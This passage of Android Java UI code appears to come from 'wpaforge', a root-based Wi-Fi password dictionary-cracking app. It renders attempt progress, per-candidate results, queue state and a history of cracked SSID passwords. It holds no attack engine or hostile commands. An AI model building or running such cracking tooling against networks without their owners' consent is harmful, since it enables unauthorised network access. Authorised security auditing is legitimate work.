                    : L.s("已按「关键」筛选\n共 " + total + " 行都是诊断信息 · 点「详情」查看",
                          "Filtered to Key\nall " + total
                                  + " lines are diagnostics · tap “Detail”");
        }
        if (!streamDetailMode) {
            /* 全部态仍为空：剩下的全是 DETAIL（诊断），只有「详情」能看到。 */
            return L.s("共 " + total + " 行都是诊断信息\n点「详情」查看（自检 / 底层事件）",
                    "All " + total + " lines are diagnostics\n"
                            + "tap “Detail” (startup checks / low-level events)");
        }
        /* 详情态已经最宽了，还渲染不出来 —— 这是真异常，如实说，别继续指路。 */
        return L.s("共有 " + total + " 行记录，但都渲染不出来\n请点「清空」后重试",
                total + " lines recorded but none could be rendered\n"
                        + "tap “Clear” and try again");
    }

    /** 在给定筛选态下会显示多少行（只数，不渲染）。 */
    private int countVisible(boolean keyOnly, boolean detail) {
        int n = 0;
        for (LogLine l : streamLines) {
            if (io.github.wlmosv_png.wpaforge.ui.LogFilter
                    .visible(l.kind, keyOnly, detail)) n++;
        }
        return n;
    }

    /** 破解页显示当前模式 */
    /**
     * 破解页那一行「通道 · 速度」。
     *
     * 只有一种通道（Root），所以不写「执行方式:」暗示可切换。
     *
     * 这一行不可点。可用性由上面的设置页实时检测负责，
     * 这里只报「用什么通道 + 实测多快」。
     */
    private void updateConnectMode() {
        // 破解页不再展示 Wi-Fi 开关状态（见 buildUi 里的说明）。
        if (connectModeView == null) return;
        // 用「每条约 X 秒」而不是「X 条/秒」。
        // 0.1 条/秒看着像「没在动」，换算成「每条约 10 秒」
        // 用户才知道该等多久 —— 后者才是他真正关心的信息。
        //
        // 数字来源分两种，必须说清楚是哪种：
        //   · 任务在跑 → **本次任务的实时实测值**（引擎的净尝试耗时 / 已试条数）
        //   · 没在跑   → 上一次的滚动平均，标注「上次」，不再冒充本次
        long live = 0;
        CrackService svc = liveService();
        if (svc != null) live = svc.currentRateMs();
        // 口径要写清楚（这是最近 20 条的实时节奏，不是整轮平均），但**不能写太长** ——
        // 这一行在真机上会被 ellipsize 截成「（近 20…」（2026-10-24 用户截图）。
        // 所以：短标签 + 短单位；同时允许折两行兜底（窄屏/大字号不会再被切掉）。
        if (live > 0) {
            connectModeView.setText(L.f("Root 通道 · %.1f 秒/条 · 近 20 条",
                    "Root channel · %.1fs/attempt · last 20",
                    live / 1000.0));
        } else {
            long ms = Prefs.avgMsPerItem(this);
            connectModeView.setText(L.f("Root 通道 · 上次 %.1f 秒/条",
                    "Root channel · %.1fs/attempt (last run)",
                    ms / 1000.0));
        }
        connectModeView.setTextColor(ACCENT);
    }

    /** 破解页显示当前选中的字典 */
    private void updateConnectDict() {
        if (connectDictView == null) return;
        /*
         * 1.9.86 修复（P0）：显示优先级必须与「实际在跑的东西」对齐。
         *
         * 旧实现：只要 usePlanMode 为真、且盘上有个非空计划，就无条件显示计划。
         * 于是计划已经 STOPPED/DONE_HIT、队列里却在跑一条普通任务时，
         * 界面写着「多字典计划 · 已结束」，用户完全不知道当前跑的是哪一本 ——
         * 这正是用户报的「实际在跑，但我也不知道跑的是哪一本」。
         *
         * 现在的判据顺序：
         *   ① 有**活着的**计划（未终态且服务端正在用）→ 显示计划第几本；
         *   ② 没有活计划，但队列里有正在跑/暂停的任务 → 显示**那条任务**的字典；
         *   ③ 都没有 → 回到单字典显示。
         *
         * <p>1.9.114：入口判据从裸 {@code usePlanMode} 换成 {@link #runningMode()}。
         * 前者是「用户下次想跑什么」，后者才是「现在跑什么」——
         * 用户暂停计划、改选了单字典之后，这一行必须立刻改口说单字典，
         * 否则他看到的还是那份已经不跑的计划。 */
        if (RUN_PLAN.equals(runningMode())) {
            io.github.wlmosv_png.wpaforge.audit.DictPlan lp = livePlan();
            if (lp != null && !lp.items.isEmpty() && !lp.state.isTerminal()) {
                io.github.wlmosv_png.wpaforge.audit.DictPlan.Item cur = lp.current();
                connectDictView.setText(L.f("多字典计划 · %d 本 · 当前「%s」",
                        "Plan · %d dictionaries · now \"%s\"",
                        lp.items.size(), cur == null ? "-" : cur.name));
                connectDictView.setTextColor(ACCENT);
                updateEmptyHint();
                return;
            }
        }
        /* ② 队列里真正在跑/暂停的那条任务 —— 计划已结束时它是唯一可信来源。 */
        TaskQueue.Task live = liveQueueTask();
        if (live != null) {
            String nm = live.dictName == null || live.dictName.isEmpty()
                    ? L.s("字典", "Dictionary") : live.dictName;
            String tag = live.fromPlan
                    ? L.s("计划任务 · 正在执行", "plan task · running")
                    : L.s("单字典 · 正在执行", "single · running");
            if (live.state == TaskQueue.State.PAUSED) {
                tag = L.s("已暂停", "paused");
            }
            int total = live.dictSize > 0 ? live.dictSize : live.completedCount();
            String prog = total > 0 ? (live.completedCount() + "/" + total) : "";
            connectDictView.setText(L.f("%s · %s%s",
                    "%s · %s%s", tag, nm, prog.isEmpty() ? "" : ("  " + prog)));
            connectDictView.setTextColor(live.state == TaskQueue.State.PAUSED
                    ? AmberTheme.WARN : ACCENT);
            updateEmptyHint();
            return;
        }
        int n = dictCount();
        if (n <= 0) {
            connectDictView.setText(L.s("未选择字典 —— 点这里选择",
                    "No dictionary — tap to select"));
            connectDictView.setTextColor(TEXT_DIM);
        } else {
            String name = (currentDictName == null || currentDictName.isEmpty())
                    ? L.s("字典", "Dictionary") : currentDictName;
            /* 条数**前置**（2026-12-05，真机虚拟屏）。
             *
             * 旧顺序是「名字 · 条数」，END 省略时末尾的条数正好被吃掉 ——
             * 真机截图里英文只剩「Targeted · B214 · d710dbcf   ·…」。
             * 条数是用户最先要看的数，放最前面；名字长就截名字。
             *
             * 例：中文「116 条 · 定向派生 · B214 · d710dbcf」
             *     英文「116 entries · Targeted · B214 · d710dbcf」 */
            connectDictView.setText(n + L.s(" 条   ·   ", " entries   ·   ") + name);
            connectDictView.setTextColor(OK_GREEN);
        }
        updateEmptyHint();
    }

    /**
     * 队列里**真正在跑或暂停**的那条任务（1.9.86）。
     *
     * <p>用它回答「现在到底跑的是哪一本」—— 计划对象在计划结束/未接管时
     * 完全不可信（可能为空、可能是上一轮的残留），队列才是执行的真相。
     *
     * @return 正在 RUNNING 的任务；没有则返回第一条 PAUSED；都没有返回 null
     */
    private TaskQueue.Task liveQueueTask() {
        /* 1.9.115：**只看本目标**。
         *
         * 旧实现遍历整条队列、不看目标。真机实测（2026-12-20，队列里跨 2 个网络）：
         * 切到一个**一条任务都没有**的网络后，字典行仍写着
         * 「已暂停 · <另一个网络的字典> 7/1944」、进度卡仍显示那个网络的
         * 0.36%、「继续」也还亮着 —— 整个破解页在展示别的网络的状态。
         *
         * 这里不再自己遍历：唯一实现是 {@link #liveQueueTaskForTarget(String)}，
         * 本方法只是「当前目标」的简写。这样任何调用点都不可能再串目标
         * ——比逐个替换调用点更可靠（后者会漏）。 */
        return liveQueueTaskForTarget(currentTargetKey());
    }

    /**
     * 字典条数：优先用内存里的候选列表，其次用从权威恢复出来的显示值。
     * <p>这样「后台跑着 → 回前台」时，即使候选列表还在后台读盘，
     * 界面上也不会显示成「未选择字典」。
     */
    private int dictCount() {
        if (currentDict != null && !currentDict.isEmpty()) return currentDict.size();
        return Math.max(0, dictSizeShown);
    }

    /** 服务状态回调 */
    private final CrackService.UiCallback svcCallback = new CrackService.UiCallback() {
        @Override
        public void onQueueChanged(java.util.List<TaskQueue.Task> queue) {
            ui.post(() -> {
                queueCache.clear();
                queueCache.addAll(queue);
                renderQueue();
                renderProgressCardState();   // 同上：队列变了就重画状态行
                // 队列是持久化权威：界面被重建后靠它把「目标/字典」的显示补回来
                restoreSelectionFromAuthority();
                // 接力切换字典时，队列变了、计划 index 也变了 —— 必须同步刷新
                // 「当前字典」卡与「计划/第几本」行，否则 A 切 B 后还显示 A。
                updateDictStatus();
                updateConnectDict();
                refreshPlanLine();
                // 下一本**真正接管**（出现新的 RUNNING 任务）后，收掉上一本的结算卡：
                // 否则「正在准备下一本」会一直挂着，与新字典的运行状态打架。
                if (!resultCardTaskId.isEmpty()) {
                    for (TaskQueue.Task t : queueCache) {
                        if (t.state == TaskQueue.State.RUNNING && !t.id.equals(resultCardTaskId)) {
                            hideResultCard();
                            resultCardTaskId = "";
                            break;
                        }
                    }
                }
            });
        }

        @Override
        public void onAttempt(int index, int total, String candidate) {
            // 只更新「当前候选」那一行文字。
            //
            // 进度条本身**不在这里画** —— onAttempt 用的 index 与
            // onProgress 用的 tested 是两套计数，交替刷新会让进度条来回跳。
            // 统一由 onProgress 负责，这里只报当前在试什么。
            ui.post(() -> {
                /* 1.9.69：新一轮（含点「继续」续跑）一开口，先把上一轮的结算卡收掉。
                 * 旧逻辑只在「出现另一条 RUNNING 任务」时才收卡，同一个任务续跑时
                 * taskId 不变 → 收卡分支永不触发 → 页面上同时挂着
                 * 「收尾完成 · 原来的网络已写回」与「正在运行 1.8%」（用户截图复现）。 */
                if (resultCard != null && resultCard.getVisibility() == View.VISIBLE) {
                    hideResultCard();
                }
                curCandIndex = index;
                // 总条数在第一条候选开始时就已经确定（服务传进来的 total），
                // 这里只是把它显示出来 —— 不额外查询、不重新统计。
                /* 1.9.69：不再用「上一次 onProgress 的 lastTested」配「计划剩余条数」
                 * 现拼一行 —— 那正是「6 / 332」的出处（分子是上一轮的、分母是计划口径，
                 * 与任务卡的 44 / 336 天生对不上）。统一交给 runningTaskForProgress()。 */
                syncProgressModel(lastTested);
                int[] pair0 = progressPair();
                final int done0 = pair0[0];
                final int denom0 = pair0[1] > 0 ? pair0[1] : total;
                renderCountsLine();
                renderProgressCardState();
                /* 1.9.112：字典卡那两行也必须跟着跑。
                 *
                 * onQueueChanged 只在**任务切换 / 收尾**时推一次，运行期间不推 ——
                 * 于是「正在执行 · 内置生成器 12/2493」里的 12 会一直冻在打开时的值，
                 * 「约 N 分钟 / 剩余 N 条」同样不动。这正是用户说的
                 * 「下面已经在跑，上面没变化也不行」。
                 *
                 * 这里放 onAttempt（每条约 6 秒一次）足够，不会造成重排压力：
                 * 两行都只是 setText，不重建布局树。 */
                updateConnectDict();
                updateDictStatus();
                // 方案 A：候选不再塞在进度条脚下的小字里，
                // 而是独立的「正在试」区（等宽大字 + 上两条）。
                candTicker.push(candidate);
                renderCandidates();
                if (connectProgress != null) {
                    connectProgress.setVisibility(View.VISIBLE);
                    // 首帧也得给个形：stages 为空时 onMeasure 只给 dp(20)，
                    // 轨道画不全（表现为「第一条候选没有进度条」）。
                    /* 1.9.69：首帧的进度条也必须用统一口径（done0 / denom0）。
                     * 原来这里拿 onAttempt 的 index-1 与「计划剩余条数」算，
                     * 于是同一屏出现「15.5%」（大字）与「1.2%」（轨道标签）两个百分比。 */
                    float p = denom0 > 0 ? (float) done0 / denom0 : 0f;
                    java.util.List<io.github.wlmosv_png.wpaforge.ui.StagedProgress.Stage> s0 =
                            new java.util.ArrayList<>();
                    s0.add(new io.github.wlmosv_png.wpaforge.ui.StagedProgress.Stage(
                            p, io.github.wlmosv_png.wpaforge.ui.CrackHud
                                    .percentLabel(done0, denom0)));
                    connectProgress.setStages(s0);
                    connectProgress.setDone(false);
                    // **不要在这里 setText** —— 进度文字只归 onProgress 管。
                    // 我先前的版本在这里写了一次空标题，结果 onProgress 刚写上的
                    // 「还剩多久」在下一条候选开始时又被清掉，界面上大部分时间空着
                    // （2026-10-24 实机反馈「大字不显示」）。
                }
            });
        }

        @Override
        public void onAttemptResult(String candidate, boolean hit, long ms, String detail) {
            onAttemptResultDetail(candidate, hit, ms, detail, null, null, null, null, null);
        }

        @Override
        public void onAttemptResult(String candidate, boolean hit, long ms, String detail,
                                    io.github.wlmosv_png.wpaforge.audit.CrackEngine.Verdict v) {
            onAttemptResultDetail(candidate, hit, ms, detail, v, null, null, null, null);
        }

        @Override
        public void onAttemptResultFull(String candidate, boolean hit, long ms, String detail,
                                        io.github.wlmosv_png.wpaforge.audit.CrackEngine.Verdict v,
                                        io.github.wlmosv_png.wpaforge.audit.EvidenceGrade.Level g) {
            onAttemptResultDetail(candidate, hit, ms, detail, v, g, null, null, null);
        }

        @Override
        public void onAttemptResultFull(String candidate, boolean hit, long ms, String detail,
                                        io.github.wlmosv_png.wpaforge.audit.CrackEngine.Verdict v,
                                        io.github.wlmosv_png.wpaforge.audit.EvidenceGrade.Level g,
                                        String reason) {
            onAttemptResultDetail(candidate, hit, ms, detail, v, g, reason, null, null);
        }

        /**
         * **唯一的结果落地入口**（1.9.66）：带 attemptId 与来源，**每条只追加一次**。
         *
         * <p>修复 1.9.65 的双重追加：CrackService 先调 5 参、再调 7 参，7 参又回调
         * 5 参 → 每条结果被追加两次（合并成 ×2，且首次用陈旧 grade）。现在
         * 服务端只调本方法，本方法 append 一次，grade/reason/attemptId/source 全新鲜。
         */
        @Override
        public void onAttemptResultDetail(String candidate, boolean hit, long ms, String detail,
                                          io.github.wlmosv_png.wpaforge.audit.CrackEngine.Verdict v,
                                          io.github.wlmosv_png.wpaforge.audit.EvidenceGrade.Level g,
                                          String reason, String attemptId, String source) {
            lastCrackGrade = g;
            lastCrackReason = reason;
            if (attemptId != null) lastAttemptId = attemptId;
            if (source != null) lastCrackSource = source;
            final String fReason = reason;
            final String fAttempt = attemptId == null ? "" : attemptId;
            final String fSource = source == null ? "" : source;
            ui.post(() -> {
                String pw = io.github.wlmosv_png.wpaforge.ui.Redact.pwAt(curCandIndex, candidate);
                if (v == null) {
                    appendStreamDetail("·  " + pw + " (" + ms + "ms " + detail + ")", TEXT_DIM);
                    updateConnectMode();
                    return;
                }
                io.github.wlmosv_png.wpaforge.ui.ResultCategory.Kind rk =
                        io.github.wlmosv_png.wpaforge.ui.ResultCategory.of(v, g, reason);
                // 1.9.67：颜色按**用户表达**决定 —— 普通未命中一律中性灰，
                // 只有命中(绿)/已证实错误(红)/环境异常(红)才上色。
                // 逐条未命中不再是「故障」，不该满屏红色。
                io.github.wlmosv_png.wpaforge.ui.UserOutcome.Kind uk =
                        io.github.wlmosv_png.wpaforge.ui.UserOutcome.of(rk);
                int color;
                switch (uk) {
                    case HIT: color = OK_GREEN; break;
                    case PROVEN_WRONG: color = DANGER; break;
                    case ENV_ERROR: color = DANGER; break;
                    default: color = AmberTheme.TEXT_DIM;
                }
                appendResultRecord(rk, fReason, curCandIndex, ms, System.currentTimeMillis(),
                        fAttempt, v, g, fSource, color);
                if (hit) showHitCard(candidate, ms, detail);
                lastCrackVerdict = v;
                renderProgressCardState();
                updateConnectMode();
            });
        }

        /**
         * 实时结论分布（UI 第二轮）。
         *
         * <p>三个数都来自**引擎的唯一统计入口**（{@code VerdictTally}），
         * 界面不重新推断任何一条：
         * <ul>
         *   <li>已证实错误 → 危险色（这条密码被证明了是错的）</li>
         *   <li>未确定 → 告警色（我们没拿到证据，下次还会重试）</li>
         * </ul>
         * 网络级失败已包含在「未确定」里（口径见 CrackEngine.inconclusiveCount），
         * 这里不再单独加一列，避免把「环境问题」摆成第五种结论。
         */
        @Override
        public void onTally(int confirmed, int inconclusive, int networkAuthFail) {
            ui.post(() -> {
                lastTallyConfirmed = confirmed;
                lastTallyInconclusive = inconclusive;
                lastTallyNetAuthFail = networkAuthFail;
                renderStats();
                refreshPlanLine();
            });
        }

        @Override
        public void onTallyFull(int confirmed, int inconclusive, int networkAuthFail,
                                int environmentErrors, int executed, int hit) {
            ui.post(() -> {
                lastTallyEnvErrors = environmentErrors;
                lastTallyExecuted = executed;
                lastTallyHit = hit;
                renderStats();
                renderProgressCardState();
            });
        }

        @Override
        public void onTallyNoMatch(int noMatch) {
            ui.post(() -> {
                pgNoMatch = Math.max(0, noMatch);
                renderStats();
            });
        }

        public void onTallyCategorized(int suspectedWrong, int notFinished,
                                       int undecided, int envErrors) {
            ui.post(() -> {
                lastTallySuspected = suspectedWrong;
                lastTallyNotFinished = notFinished;
                lastTallyUndecided = undecided;
                // onTallyCategorized 也带 envErrors，二者取并集更稳（取最新）
                if (envErrors > lastTallyEnvErrors) lastTallyEnvErrors = envErrors;
                renderStats();
                renderProgressCardState();
            });
        }

        /**
         * 执行游标 / 待复验 / 阶段（1.9.69）。
         *
         * <p>引擎每执行完一条就会调它一次，所以「已试」是**真执行位置**，
         * 不是靠 onProgress 那些只在有结论时才涨的数字拼出来的。
         * 复验轮不产生 onProgress（它不是第一轮的进度），进度只能从这里来；
         * 此时**不显示剩余时间** —— 样本不足时编一个 ETA 属于误导。
         */
        @Override
        public void onCursorState(int execIndexP, int recheckCount, int phase,
                                  int phaseTotal, int phaseDone) {
            ui.post(() -> {
                pgExec = Math.max(0, execIndexP);
                pgRecheck = Math.max(0, recheckCount);
                pgExcluded = Math.max(0, io.github.wlmosv_png.wpaforge.CrackService.lastExcludedCount());
                pgPhase = phase == 2 ? 2 : 1;
                io.github.wlmosv_png.wpaforge.audit.TaskQueue.Task pt = runningTaskForProgress();
                if (pt != null) {
                    if (pt.dictSize > 0) pgDictSize = pt.dictSize;
                    pgHit = pt.state == io.github.wlmosv_png.wpaforge.audit.TaskQueue.State.DONE_HIT ? 1 : 0;
                }
                if (pgPhase == 2) {
                    pgPhaseTotal = phaseTotal;
                    pgPhaseDone = phaseDone;
                }
                renderCountsLine();
                renderStats();
                // 1.9.69：任务卡要**实时**跟着执行位置走（用户反馈「底下的数字不实时」）。
                // 只更新缓存对象 + 轻量重画，不触发磁盘读（refreshQueue 会 load）。
                io.github.wlmosv_png.wpaforge.audit.TaskQueue.Task live = runningTaskForProgress();
                if (live != null) {
                    live.execIndex = Math.max(live.execIndex, pgExec);
                    live.excluded = Math.max(0, pgExcluded);
                    // 不动 recheckCsv：它是落盘权威，界面只读 recheckCount()。
                    renderQueue();
                }
                if (connectProgress != null && pgPhase == 2 && pgPhaseTotal > 0) {
                    // 复验轮：进度条与百分比都走 progressPair（整体口径，单调不减），
                    // 阶段进度另用文字「复验 a/b」表达，两者不混。
                    final int[] p2 = progressPair();
                    final int d2 = p2[0];
                    final int t2 = p2[1] > 0 ? p2[1] : d2;
                    connectProgress.setVisibility(View.VISIBLE);
                    java.util.List<io.github.wlmosv_png.wpaforge.ui.StagedProgress.Stage> st =
                            new java.util.ArrayList<>();
                    st.add(new io.github.wlmosv_png.wpaforge.ui.StagedProgress.Stage(
                            t2 > 0 ? (float) d2 / t2 : 0f,
                            io.github.wlmosv_png.wpaforge.ui.CrackHud.percentLabel(d2, t2)));
                    connectProgress.setStages(st);
                    connectProgress.setDone(false);
                    if (statPctView != null) {
                        statPctView.setText(io.github.wlmosv_png.wpaforge.ui.CrackHud
                                .percentLabel(d2, t2));
                        statPctView.setTextColor(ACCENT);
                    }
                    connectProgress.setText(L.s("复验 " + pgPhaseDone + " / " + pgPhaseTotal,
                            "Recheck " + pgPhaseDone + " / " + pgPhaseTotal), "");
                }
            });
        }

        public void onProgress(int tested, int total, double rate, long etaMs) {
            ui.post(() -> {
                lastTested = tested;
                lastTotal = total;
                /* 1.9.69：进度口径统一（用户截图「下面和上面对不上」）。
                 *
                 * 症状：同一屏上进度卡写「已执行 6 / 总数 332」，任务卡写
                 * 「已试 44 / 336」—— 分子分母都不一样，谁也说不清哪个算数。
                 *
                 * 根因是两套计数各写各的：
                 *   · 引擎 onProgress 传的是「本轮起点 + 本轮已试」的绝对位置；
                 *   · 任务卡用 Task.completedCount()（续跑边界 + 历次已试）。
                 * 两者都是真实进度的**下界**，却从来没人把它们放在一起算。
                 *
                 * 现在只算一次：done = max(两者)，分母固定为**字典总条数**。
                 * 进度卡、进度条、任务卡三处共用这一个数，不可能再打架。
                 */
                io.github.wlmosv_png.wpaforge.audit.TaskQueue.Task liveTask = runningTaskForProgress();
                if (liveTask != null) liveTask.liveRoundTested = tested;
                syncProgressModel(tested);
                final int[] pair = progressPair();
                final int done = pair[0];
                final int denom = pair[1] > 0 ? pair[1] : total;
                if (connectProgress == null) return;
                connectProgress.setVisibility(View.VISIBLE);
                float outer = denom > 0 ? (float) done / denom : 0f;
                // 方案 A：进度只留一条轨道（原来三条轨道把同一件事说了三遍），
                // 主视觉是「剩多久」，副标题是「已试多少 · 多快」。
                java.util.List<io.github.wlmosv_png.wpaforge.ui.StagedProgress.Stage> st =
                        new java.util.ArrayList<>();
                st.add(new io.github.wlmosv_png.wpaforge.ui.StagedProgress.Stage(
                        outer, io.github.wlmosv_png.wpaforge.ui.CrackHud.percentLabel(done, denom)));
                connectProgress.setStages(st);
                connectProgress.setDone(false);
                /* 进度条上只留「还剩多久」这一行大字；脚注不再重复写。
                 * 上一版条里写「56 / 60 · 17 条/分」，卡片下面又写一遍
                 * 「17 条/分 … 剩 13 秒」——同一屏两组一模一样的数字。 */
                connectProgress.setText(
                        io.github.wlmosv_png.wpaforge.ui.CrackHud.etaLabel(etaMs),
                        "");

                // Obsidian Amber：同一组数字再喂给「大数字区」。
                // **不重新计算任何东西** —— tested/total/rate/etaMs 全部是服务
                // 在这次回调里传进来的原始值，格式化仍走既有的 CrackHud。
                // 速率/剩余拿不到时显示「待测/待估」，不编一个数字出来。
                // 1.9.69：四个数只在 renderCountsLine() 里算一次
                renderCountsLine();
                if (statPctView != null) {
                    boolean known = total > 0;
                    statPctView.setText(known
                            ? io.github.wlmosv_png.wpaforge.ui.CrackHud
                                    .percentLabel(done, denom)
                            : "—");
                    statPctView.setTextColor(known ? ACCENT : AmberTheme.TEXT_FAINT);
                }
                if (statRateView != null) {
                    String rl = io.github.wlmosv_png.wpaforge.ui.CrackHud.ratePerMin(rate);
                    statRateView.setText(rl.isEmpty()
                            ? L.s("速率 待测", "rate —") : rl);
                }
                if (statEtaView != null) {
                    // 运行期间「剩多久」只由进度条上那行大字承担，这里留空避免重复
                    statEtaView.setText("");
                }
                // 候选跑完了但还没收到"结束"回调 → 收尾中（恢复临时网络配置等）
                boolean nowFinishing = denom > 0 && done >= denom;
                if (nowFinishing && !finishingNow) {
                    // 第一次进入收尾：把进度条收掉。
                    // 它已经没有信息可给（100% 了），留着只会继续放流动效 ——
                    // 那正是用户说的"跑完了进度条还在动，像卡住"。
                    finishingStartedAt = System.currentTimeMillis();
                    if (connectProgress != null) {
                        connectProgress.setDone(false);
                        connectProgress.setVisibility(View.GONE);
                    }
                    ui.removeCallbacks(finishingTick);
                    ui.post(finishingTick);
                }
                finishingNow = nowFinishing;
                renderProgressCardState();
            });
        }

        @Override
        public void onTaskDone(TaskQueue.Task task, String hitPassword, String outcome) {
            /* 这个回调是**服务的工作线程**（wpaforge-crack）调进来的，
             * 所以这里**一个字都不许碰 View**。
             *
             * <p>线上抓到的第二次崩溃就是这个：
             * {@code CalledFromWrongThreadException: Expected main, Calling wpaforge-crack}
             * —— 我把 finishNote.setVisibility / showResultCard 写在了 ui.post 外面。
             * 所有界面动作一律进 ui.post，没有例外。 */
            ui.post(() -> {
                finishingNow = false;
                ui.removeCallbacks(finishingTick);
                if (finishNote != null) finishNote.setVisibility(View.GONE);
                /* 界面代码抛异常**不能**把状态机留在"收尾中"：
                 * 上一轮就是 showResultCard 里 NPE → 后面的
                 * renderProgressCardState 没执行 → 界面永远停在收尾中。 */
                try {
                    showResultCard(task, outcome);
                } catch (Throwable t) {
                    appendStreamColored(L.s("结算卡显示失败（不影响破解结果）: ",
                            "result card failed (result unaffected): ") + t, DANGER);
                }
                // 只用于显示：把服务报回来的真实结论记下来给进度卡的状态行用。
                // 这里**不判定**成功/失败，只是把 outcome 换个说法展示。
                // 1.9.67：收尾文案用用户表达（未找到匹配密码），不再写「已结束 · 未命中」。
                lastOutcomeLabel = "DONE_HIT".equals(outcome)
                        ? L.s("破解成功", "Cracked")
                        : "PAUSED".equals(outcome)
                            ? L.s("已暂停", "Paused")
                            : "STOPPED".equals(outcome)
                                ? L.s("已停止", "Stopped")
                                : io.github.wlmosv_png.wpaforge.ui.UserOutcome
                                        .finishSummary(false, lastTallyConfirmed,
                                                lastTallyInconclusive, L.isZh());
                lastOutcomeColor = "DONE_HIT".equals(outcome) ? OK_GREEN
                        : "STOPPED".equals(outcome) ? DANGER : io.github.wlmosv_png
                                .wpaforge.ui.AmberTheme.TEXT_DIM;
                // P3 修复：**任务结束时必须把「正在尝试」标签改掉**。
                //
                // 旧实现只在 startConnect() 里把标签设成「正在尝试」，结束后
                // 再没有任何地方改它 —— 于是命中后界面仍显示「正在尝试 <密码>」，
                // 与同一屏的「已命中」并存（真机 2026-11-02 亲眼所见）。
                // 这里按 outcome 换成陈述语态，并且**不冒充成功**：
                // 命中就说「已命中」，其余一律「最后尝试」（试过，不代表成功）。
                if (candLabel != null) {
                    candLabel.setText("DONE_HIT".equals(outcome)
                            ? L.s("已命中 · 该候选", "MATCHED · this candidate")
                            : L.s("最后尝试", "LAST TRIED"));
                    candLabel.setTextColor("DONE_HIT".equals(outcome)
                            ? OK_GREEN : io.github.wlmosv_png.wpaforge.ui.AmberTheme.TEXT_DIM);
                }
                histSummary = null;      // 有新记录，让统计缓存失效
                if ("DONE_HIT".equals(outcome)) {
                    appendStreamColored(L.s("⚡ 密钥命中 ", "★ HIT!") + task.ssid + " = "
                            + io.github.wlmosv_png.wpaforge.ui.Redact.pwAt(curCandIndex, hitPassword),
                            OK_GREEN);
                    Toast.makeText(MainActivity.this,
                            L.s("破解成功: ", "Cracked: ") + task.ssid, Toast.LENGTH_LONG).show();
                    // 记一笔历史
                    HistStore.append(MainActivity.this, new HistStore.Record(
                            System.currentTimeMillis(), task.ssid, task.bssid,
                            task.dictName, task.dictSize, task.testedThisRun,
                            task.elapsedMs, true, hitPassword));
                } else if ("PAUSED".equals(outcome)) {
                    appendStreamColored(L.s("已挂起（现场 ", "Paused (progress ") + task.offset + "/" + task.dictSize
                            + L.s("，可继续）", ", resumable)"), ACCENT);
                    // 暂停也不能让用户断网等着 —— 之前只有「中止」才恢复
                    restoreWifiAfterRun();
                } else if ("STOPPED".equals(outcome)) {
                    appendStreamColored(L.s("已中止（现场 ", "Stopped (progress ") + task.offset + "/" + task.dictSize + L.s("）", ")"), DANGER);
                    restoreWifiAfterRun();
                } else {
                    appendStream(L.s("任务结束: ", "Task finished: ") + task.ssid + " 未命中");
                    restoreWifiAfterRun();
                    HistStore.append(MainActivity.this, new HistStore.Record(
                            System.currentTimeMillis(), task.ssid, task.bssid,
                            task.dictName, task.dictSize, task.testedThisRun,
                            task.elapsedMs, false, null));
                }
                // 进度条收尾：命中整条变绿，停止清空
                if (connectProgress != null) {
                    if ("DONE_HIT".equals(outcome)) {
                        java.util.List<io.github.wlmosv_png.wpaforge.ui.StagedProgress.Stage> fs =
                                new java.util.ArrayList<>();
                        for (int i = 0; i < 3; i++) {
                            fs.add(new io.github.wlmosv_png.wpaforge.ui.StagedProgress.Stage(1f, ""));
                        }
                        connectProgress.setStages(fs);
                        connectProgress.setDone(true);
                        connectProgress.setText(
                                L.s("★ 命中", "★ HIT"),
                                task.ssid + " = " + (hitPassword == null ? "" : hitPassword));
                    } else if ("STOPPED".equals(outcome)) {
                        connectProgress.setDone(false);
                        connectProgress.setStages(new java.util.ArrayList<>());
                        connectProgress.setText(
                                L.s("已停止", "Stopped"), "");
                        connectProgress.setVisibility(View.GONE);
                        // 停止后「剩余」不再有意义；已完成/总数/完成度保留真实值
                        if (statEtaView != null) statEtaView.setText(L.s("剩余 已中止", "ETA —"));
                        if (statRateView != null) statRateView.setText(L.s("速率 已中止", "rate —"));
                    } else {
                        /* 未命中（及其它终态）：**把进度条收掉**。
                         * 旧版这里没有分支 → 跑完仍停在"100% + 流光动画 + 运行中"，
                         * 用户盯着它等一个永远不会来的结果，然后觉得是垃圾。
                         * 结论交给结算卡说，进度条没必要留在屏幕上继续转。 */
                        connectProgress.setDone(false);
                        connectProgress.setStages(new java.util.ArrayList<>());
                        connectProgress.setText("", "");
                        connectProgress.setVisibility(View.GONE);
                        if (statEtaView != null) statEtaView.setText(L.s("剩余 —", "ETA —"));
                        if (statRateView != null) {
                            statRateView.setText(L.s("速率 已结束", "rate —"));
                        }
                    }
                }
                renderProgressCardState();
                refreshQueue();
            });
        }

        @Override
        public void onLog(String line) {
            ui.post(() -> appendStream(line));
        }

        @Override
        public void onRestoreDone(String summary) {
            ui.post(() -> lastRestoreSummary = summary == null ? "" : summary);
        }
    };

    /** 破解页的候选流日志。切页签会重建界面，所以文本要留在字段里。 */
    /**
     * 日志缓冲。用 SpannableStringBuilder 而不是 StringBuilder ——
     * 每行要带自己的颜色，不能靠 TextView.setTextColor 统一着色
     * （那样最后一行的颜色会覆盖整个日志区，历史行颜色全被抹掉）。
     */
    private final android.text.SpannableStringBuilder streamBuffer =
            new android.text.SpannableStringBuilder();

    /** 渲染队列。会保留主滚动位置，避免列表更新后页面乱跳。 */
    private void renderQueue() {
        if (queueBox == null) return;
        final int keepY = mainScroll != null ? mainScroll.getScrollY() : 0;
        queueBox.removeAllViews();

        if (queueCache.isEmpty()) {
            // 没任务时不占位置 —— 空的时候放一块提示反而乱
            //
            // 同时把顶部进度条一并收起来。
            // 否则用户把任务全删了，那三根条还挂在那里，
            // 看起来像还在跑 **且进度不动** —— 很像死机。
            if (connectProgress != null) {
                connectProgress.setDone(false);
                connectProgress.setStages(new java.util.ArrayList<>());
                connectProgress.setText("", "");
                connectProgress.setVisibility(View.GONE);
            }
            syncButtons();
            restoreScroll(keepY);
            return;
        }

        /* 1.9.69：**不再显示汇总条**。
         *
         * 真机验收：多个任务时顶部出现一条横跨整行的「✓ 2」，视觉上像错位的横幅，
         * 而且它表达的信息（有几条已完成/暂停）在下面每张任务卡的徽章里已经写了，
         * 属于重复。用户反馈「信息太密」，这里直接去掉，只留任务卡本身。 */
        for (TaskQueue.Task task : queueCache) {
            queueBox.addView(taskCard(task));
        }
        syncButtons();
        restoreScroll(keepY);
    }

    /**
     * 恢复主滚动位置。
     *
     * 必须 clamp 到内容实际高度内 —— 队列变短后旧位置可能超出，
     * 会出现整页空白（看起来像"什么都没了"）。
     */
    private void restoreScroll(int y) {
